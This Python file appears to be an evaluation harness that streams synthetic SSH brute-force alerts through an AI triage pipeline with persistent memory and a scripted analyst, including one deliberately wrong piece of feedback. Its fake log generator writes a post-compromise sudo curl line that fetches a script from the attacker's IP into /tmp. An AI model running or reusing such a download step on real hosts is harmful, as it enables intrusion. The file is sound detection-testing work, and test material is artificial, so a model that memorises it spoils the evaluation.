"""Week 9 stream eval: does the pipeline get better over a sequence of batches, with memory carried forward?

The Week 8 suite is saturated and starts every setup with an empty store, so it can't show learning. This runs an
ordered stream of 20 daily batches (60 alerts) through 05's pipeline with one store kept across them, and house rules
the model can't know at the start. A scripted analyst answers the gate from them; the agent sees only decisions/notes.

    scanner  203.0.113.192/28 is the pentest vendor's scanner (batches 1-12: benign, the analyst rejects its blocks).
             From batch 13 the contract has ended: the same range is attacker activity and the analyst approves
             (unlearning: how soon does the old lesson stop?).
    partner  198.51.100.150 is a partner's sync job failing every few nights on a broken credential: benign, rejected.
    mistake  198.51.100.66 is a real attacker the analyst wrongly rejects once ("our new monitoring host"); it comes
             back with failed logins only (bad feedback: is the agent fooled?), then with a successful login and a
             download (more than any note covers: it must be mapped).
    attacks  fresh attackers throughout, plus one repeat attacker, so "map nothing" scores badly.

In the logs, a scanner or partner burst is identical in kind to an attacker's (failed passwords from one external IP),
so the sweep rates them HIGH and the gate proposes them. Scored in code per alert: benign (scanner before the change,
partner) is right with `TECHNIQUES: none`; an attack is right if the T1110 family is mapped.

Versions (all TRIAGE=single):
    none     05's memory, a fresh store every batch: nothing carries over (L0 across batches)
    05       05's memory kept across batches: past reports only (L2); the analyst's decisions are lost
    05b      05b's split memory kept across batches, with the gate's outcomes and the trust rule (L3)
    ceiling  05b with the house rules planted as global rules, updated on the day the contract ends

Tags: scanner first / repeat / retention (25+ alerts later) / transfer (a new IP in the range: per-IP memory can't
help, a rule could) / after change, first (the IP's first alert after the contract ended) / after change, corrected
(after the analyst approved it once since); partner first / repeat; bad feedback wrongly rejected / plain repeat /
escalated.

Run:        uv run python 09-stream-eval/stream.py [--versions none,05,05b,ceiling] [--batches 20]   (model calls)
Self-check: uv run python 09-stream-eval/stream.py --selfcheck
"""
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT / "05-multi-agent"), str(ROOT / "05b-memory-split")]

import argparse  # noqa: E402
import asyncio  # noqa: E402
import ipaddress  # noqa: E402
import json  # noqa: E402
import re  # noqa: E402
import shutil  # noqa: E402
import tempfile  # noqa: E402
import uuid  # noqa: E402
from collections import Counter, defaultdict  # noqa: E402
from datetime import UTC, datetime  # noqa: E402

from langgraph.checkpoint.memory import InMemorySaver  # noqa: E402
from langgraph.store.memory import InMemoryStore  # noqa: E402
from langgraph.types import Command  # noqa: E402

from agent import MCP_SERVERS, MODEL  # noqa: E402
from eval import CONCURRENCY, cited, families_found, usage, usd  # noqa: E402
from memory import INCIDENTS, Context  # noqa: E402
from split import SPLIT, rules_ns  # noqa: E402

DATA = ROOT / "03-MCP" / "data"
RESULTS = Path(__file__).parent / "results"  # gitignored: one JSON per run
SCANNERS = ipaddress.ip_network("203.0.113.192/28")
PARTNER = "198.51.100.150"  # a partner's nightly sync job with a broken credential: benign, every few nights
BAD = "198.51.100.66"  # a real attacker the analyst wrongly lets through once (bad feedback)
REPEAT_ATTACKER = "198.51.100.30"
CHANGE = 13  # from this batch on the scanner contract has ended: the same range is now blocked (unlearning)

HOUSE_RULE = ("203.0.113.192/28 is our pentest vendor's vulnerability scanner: SSH login failures from it are "
              "authorized testing, not attacker activity.")
PARTNER_RULE = (f"{PARTNER} is our partner's nightly sync job, failing on a broken credential: its SSH login failures "
                "are known and not attacker activity.")
CHANGED_RULE = ("Since 2026-12-12 the pentest vendor's contract has ended: 203.0.113.192/28 is no longer authorized, "
                "and SSH login failures from it are attacker activity.")
# the note names the behaviour: "authorized scanner" alone was read as covering scanning but not password guessing
NOTE = ("reject: authorized scanner, our pentest vendor (203.0.113.192/28); its SSH login failures are authorized "
        "testing, not an attack")
PARTNER_NOTE = "reject: partner's nightly sync job with a broken credential; known, not an attack"
CONTRACT_NOTE = "approve: the pentest vendor's contract ended 2026-12-12; this range is no longer authorized"
WRONG_NOTE = "reject: our new monitoring host, expected"  # the analyst's mistake: it's an attacker
# the report brings up the house knowledge: the lesson reached the agent, whatever it then mapped
NOTED = re.compile(r"192/28|pentest|authori[sz]ed (?:scan|test)|partner|sync job|monitoring host|contract", re.I)
RETENTION_GAP = 25  # alerts since the IP was last seen

# shortcut: one hand-written order; shuffled streams (remaining-work item 5) come with a --seed option
# s<n> scanner 203.0.113.<n>; a fresh attacker; A repeat attacker; p partner; B bad-feedback attacker (failed logins
# only), B+ the same IP back with a successful login and a download (more than any note could cover)
SCHEDULE = [
    "s200 a A", "s201 a s202", "s201 a p", "a a a", "s201 a p", "a B a",
    "s201 A p", "s205 a a", "a s206 p", "s205 s201 a", "s202 a p", "s200 B a",
    # batch 13 on: the contract has ended (CHANGE)
    "s201 a p", "s202 a a", "s201 a A", "a s200 p", "B+ a a", "s202 a a", "s200 a p", "s205 a a",
]
USERS = ["root", "admin", "oracle", "test", "ubuntu"]
HOSTS = ["web01", "web02", "db01"]


def stream(batches: int = len(SCHEDULE)) -> list[list[dict]]:
    """The alerts per batch, with what's true about each one (`truth`: benign or attack) and its tag."""
    fresh, seen, out, n = iter(i for i in range(20, 254) if f"198.51.100.{i}" not in {REPEAT_ATTACKER, PARTNER, BAD}), \
        {}, [], 0
    approved_after = set()  # scanner IPs the analyst has approved since the change: the old lesson was corrected
    for b, line in enumerate(SCHEDULE[:batches]):
        batch, phase2 = [], b + 1 >= CHANGE
        for i, tok in enumerate(line.split()):
            ip = {"a": None, "A": REPEAT_ATTACKER, "p": PARTNER, "B": BAD, "B+": BAD}.get(tok) or \
                (f"198.51.100.{next(fresh)}" if tok == "a" else f"203.0.113.{tok[1:]}")
            last = seen.get(ip)
            if ipaddress.ip_address(ip) in SCANNERS:
                kind, truth = "scanner", "attack" if phase2 else "benign"
                if phase2:
                    tag = "after change, corrected" if ip in approved_after else "after change, first"
                    approved_after.add(ip)  # the analyst approves it at this batch's gate
                else:
                    tag = ("first" if b < 6 else "transfer") if last is None else \
                          "retention" if n - last >= RETENTION_GAP else "repeat"
            elif ip == PARTNER:
                kind, truth, tag = "partner", "benign", "first" if last is None else "repeat"
            elif ip == BAD:
                kind, truth = "bad feedback", "attack"
                tag = "wrongly rejected" if last is None else "escalated" if tok == "B+" else "plain repeat"
            else:
                kind, truth, tag = "attacker", "attack", "first" if last is None else "repeat"
            day, hour, host = f"2026-12-{b + 1:02d}", 2 + 3 * i, HOSTS[(b + i) % 3]
            what = "repeated failed SSH logins followed by a successful login" if tok == "B+" else \
                "repeated failed SSH logins"
            batch.append({"batch": b + 1, "n": n, "ip": ip, "kind": kind, "truth": truth, "tag": tag, "tok": tok,
                          "host": host, "day": day, "hour": hour,
                          "alert": f"SIEM alert {day} {hour:02d}:06Z: {what} on {host} from {ip}. Please investigate."})
            seen[ip], n = n, n + 1
        out.append(batch)
    return out


def day_log(batch: list[dict]) -> str:
    """The day's log: a deploy login (routine noise), then per alert five failed passwords a minute apart.
    The partner fails five times on its one service account; B+ fails three times, gets in and fetches a script."""
    lines = [f"{batch[0]['day']}T01:14:40Z host=web01 sshd[2240]: Accepted publickey for deploy from 10.0.4.12 "
             f"port 40022 ssh2"]
    for a in batch:
        t, pid = f"{a['day']}T{a['hour']:02d}", 3100 + a["n"]
        users = ["svc_sync"] * 5 if a["kind"] == "partner" else USERS[:3] if a["tok"] == "B+" else USERS
        for k, user in enumerate(users):
            lines.append(f"{t}:0{k}:{11 + k * 3}Z host={a['host']} sshd[{pid}]: Failed password for {user} from "
                         f"{a['ip']} port {51100 + k * 14} ssh2")
        if a["tok"] == "B+":
            lines += [f"{t}:04:02Z host={a['host']} sshd[{pid}]: Accepted password for admin from {a['ip']} port 51190 ssh2",
                      f"{t}:05:30Z host={a['host']} sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; "
                      f"COMMAND=/usr/bin/curl -s -o /tmp/u.sh http://{a['ip']}/u.sh"]
    return "\n".join(lines) + "\n"


def analyst(proposals: list[dict], batch: int) -> dict:
    """The gate's answer from the house rules the agent can't see. One deliberate mistake: BAD's first proposal."""
    def answer(ip):
        if ipaddress.ip_address(ip) in SCANNERS:
            return CONTRACT_NOTE if batch >= CHANGE else NOTE
        if ip == PARTNER:
            return PARTNER_NOTE
        return WRONG_NOTE if ip == BAD and batch < 12 else "approve"
    return {p["ip"]: answer(p["ip"]) for p in proposals}


def correct(a: dict, report: str) -> bool:
    """Benign (scanner before the change, partner): `TECHNIQUES: none`. Attack: the T1110 family is mapped."""
    ids = cited(report)
    if ids is None:
        return False  # no TECHNIQUES line: the report can't be scored, count it wrong
    return ids == set() if a["truth"] == "benign" else bool(families_found(ids, {"T1110"}))


def ceiling_rules(batch: int) -> dict[str, str]:
    """The house rules as the ceiling version holds them on a given batch (it gets the contract change on time)."""
    return {"house-scanner": CHANGED_RULE if batch >= CHANGE else HOUSE_RULE, "house-partner": PARTNER_RULE}


async def run_version(version: str, batches: list[list[dict]]) -> list[dict]:
    memory = INCIDENTS if version in ("none", "05") else SPLIT
    tenant, blocklist = f"week9-{version}-{uuid.uuid4().hex[:6]}", Path(tempfile.mkdtemp()) / "blocklist.txt"
    blocklist.touch()  # empty temp file: the real blocklist is never touched
    store, rows, total = InMemoryStore(), [], Counter()
    for batch in batches:
        if version == "ceiling":  # the house rules as of this batch, planted as global rules
            for key, text in ceiling_rules(batch[0]["batch"]).items():
                await store.aput(rules_ns(tenant), key, {"text": text, "sources": ["house"], "ips": [],
                                                         "updated_at": f"{batch[0]['day']}T00:00:00+00:00"})
        if version == "none":
            store = InMemoryStore()
        data = Path(tempfile.mkdtemp(prefix="week9-data-"))
        for name in ("ip_intel.json", "runbook.md"):
            shutil.copy(DATA / name, data / name)
        (data / "sample.log").write_text(day_log(batch))
        servers = {"ops": {**MCP_SERVERS["ops"], "env": {"OPS_DATA": str(data)}}}
        config = {"tags": ["week9", "stream", version], "max_concurrency": CONCURRENCY,
                  "metadata": {"version": version, "batch": batch[0]["batch"], "model": MODEL},
                  "configurable": {"thread_id": f"{tenant}-b{batch[0]['batch']}"}}
        # the batch's day as the run's clock: memory records (and what the lookup shows) carry stream time
        context = Context(tenant=tenant, blocklist=str(blocklist), now=f"{batch[0]['day']}T23:00:00+00:00")
        from pipeline import pipeline  # imported late: pipeline reads TRIAGE at import
        try:
            async with pipeline(store, InMemorySaver(), servers, memory) as graph:
                state = await graph.ainvoke({"alerts": [a["alert"] for a in batch]}, config, context=context)
                paused = state.get("__interrupt__")
                proposed = paused[0].value["proposals"] if paused else []
                if paused:
                    state = await graph.ainvoke(Command(resume=analyst(proposed, batch[0]["batch"])), config, context=context)
        finally:
            shutil.rmtree(data)
        triaged = sorted(state["triaged"], key=lambda t: t["index"])
        total += usage(state["sweep_messages"]) + sum((usage(t["messages"]) for t in triaged), Counter())
        for a, t in zip(batch, triaged):
            report = t["messages"][-1].text
            rows.append({**a, "version": version, "correct": correct(a, report), "noted": bool(NOTED.search(report)),
                         "cited": sorted(cited(report) or []), "proposed": a["ip"] in {p["ip"] for p in proposed},
                         "report": report})
        ok = sum(r["correct"] for r in rows[-len(batch):])
        print(f"  {version} batch {batch[0]['batch']:2}: {ok}/{len(batch)} right, proposed {len(proposed)}")
    cost = usd(total, MODEL)
    print(f"  {version}: ≈ ${cost:.4f}" if cost is not None else "")
    return rows


def summary(rows: list[dict]) -> dict[str, str]:
    """Per version, in each group the stream was built to measure: right / total, and how many reports noted the
    house knowledge (the lesson reached the report, whether or not the mapping followed it)."""
    groups, noted = defaultdict(list), defaultdict(int)
    for r in rows:
        key = "attacker (all)" if r["kind"] == "attacker" else f"{r['kind']}: {r['tag']}"
        groups[key].append(r["correct"])
        noted[key] += r.get("noted", False)
        if r["kind"] == "attacker" and r["tag"] == "repeat":
            groups["attacker: repeat"].append(r["correct"])
    return {k: f"{sum(v)}/{len(v)} n{noted[k]}" if k in noted else f"{sum(v)}/{len(v)}"
            for k, v in sorted(groups.items())}


async def main(versions: list[str], n_batches: int) -> None:
    batches = stream(n_batches)
    rows = []
    for v in versions:
        rows += await run_version(v, batches)
    table = {v: summary([r for r in rows if r["version"] == v]) for v in versions}
    keys = sorted({k for t in table.values() for k in t})
    print(f"\nright/total, n = reports that noted the house knowledge\n{'':34}" + "".join(f"{v:>12}" for v in versions))
    for k in keys:
        print(f"{k:34}" + "".join(f"{table[v].get(k, '-'):>12}" for v in versions))
    RESULTS.mkdir(exist_ok=True)
    out = RESULTS / f"{datetime.now(UTC):%Y%m%dT%H%M%S}-{MODEL}.json"
    out.write_text(json.dumps({"model": MODEL, "batches": n_batches, "summary": table, "rows": rows}, indent=1))
    print(f"\nrows: {out.relative_to(ROOT)}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--versions", default="none,05,05b,ceiling")
    parser.add_argument("--batches", type=int, default=len(SCHEDULE))
    parser.add_argument("--selfcheck", action="store_true")
    args = parser.parse_args()
    if not args.selfcheck:
        bad = set(args.versions.split(",")) - {"none", "05", "05b", "ceiling"}
        assert not bad, f"unknown versions: {bad}"
        asyncio.run(main(args.versions.split(","), args.batches))
        sys.exit()

    s = stream()
    flat = [a for b in s for a in b]
    tags = Counter((a["kind"], a["tag"]) for a in flat)
    print(len(flat), "alerts", dict(tags))
    assert len(s) == 20 and len({a["n"] for a in flat}) == len(flat) == 60
    assert tags[("scanner", "transfer")] == 2 and tags[("scanner", "retention")] == 2, tags
    assert tags[("scanner", "repeat")] == 5, tags
    assert tags[("scanner", "after change, first")] == 4 and tags[("scanner", "after change, corrected")] == 3, tags
    assert tags[("partner", "first")] == 1 and tags[("partner", "repeat")] >= 6, tags
    assert [a["tag"] for a in flat if a["ip"] == BAD] == ["wrongly rejected", "plain repeat", "escalated"]
    assert all(a["truth"] == "attack" for a in flat if a["batch"] >= CHANGE and a["kind"] == "scanner")
    assert all(a["truth"] == "benign" for a in flat if a["kind"] == "partner")
    assert all(ipaddress.ip_address(a["ip"]) not in SCANNERS for a in flat if a["kind"] == "attacker")
    log = day_log(s[0])
    assert log.count("Failed password") == 15 and "203.0.113.200" in log and log.count("\n") == 16
    esc = day_log(next(b for b in s if any(a["tok"] == "B+" for a in b)))
    assert "Accepted password for admin from 198.51.100.66" in esc and "COMMAND=/usr/bin/curl" in esc
    assert day_log([next(a for a in flat if a["kind"] == "partner")]).count("svc_sync") == 5
    assert analyst([{"ip": "203.0.113.205"}, {"ip": "198.51.100.21"}, {"ip": PARTNER}, {"ip": BAD}], 6) == \
        {"203.0.113.205": NOTE, "198.51.100.21": "approve", PARTNER: PARTNER_NOTE, BAD: WRONG_NOTE}
    assert analyst([{"ip": "203.0.113.200"}, {"ip": BAD}], CHANGE) == {"203.0.113.200": CONTRACT_NOTE, BAD: "approve"}
    from gate import decide
    assert decide([{"ip": "x"}], {"x": CONTRACT_NOTE}) == [{"ip": "x"}]  # the gate accepts an approval with a note
    assert ceiling_rules(CHANGE)["house-scanner"] == CHANGED_RULE and ceiling_rules(1)["house-scanner"] == HOUSE_RULE
    benign, attack = {"truth": "benign"}, {"truth": "attack"}
    assert correct(benign, "known scanner\nTECHNIQUES: none") and not correct(benign, "TECHNIQUES: T1110.001")
    assert correct(attack, "TECHNIQUES: T1110.001, T1078") and not correct(attack, "TECHNIQUES: none")
    assert not correct(benign, "no line")
    t = summary([{**a, "correct": a["truth"] == "attack", "noted": False} for a in flat])
    assert t["partner: repeat"] == "0/7 n0" and t["scanner: after change, first"] == "4/4 n0", t
    assert NOTED.search("an authorized scan from the vendor") and not NOTED.search("password guessing from 203.0.113.9")
    print("ok")
